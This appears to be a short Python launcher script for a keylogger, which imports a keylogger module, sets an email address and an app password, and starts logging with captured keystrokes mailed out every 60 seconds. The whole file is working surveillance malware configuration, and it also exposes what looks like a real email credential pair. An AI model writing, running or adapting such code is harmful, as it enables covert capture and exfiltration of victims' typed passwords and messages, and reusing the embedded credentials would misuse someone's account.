#!/usr/bin/env python
import keylogger

# Create the object with your settings
# CHANGE THESE TO YOUR ACTUAL EMAIL AND PASSWORD
my_email="casperkoanyx@gmail.com"
my_password="vkftlbfclnwxqwjx" # your app passwor open readme.md
time_interval=60 # Send an email every 60 seconds

my_keylogger=keylogger.Keylogger(time_interval,my_email,my_password)
my_keylogger.start()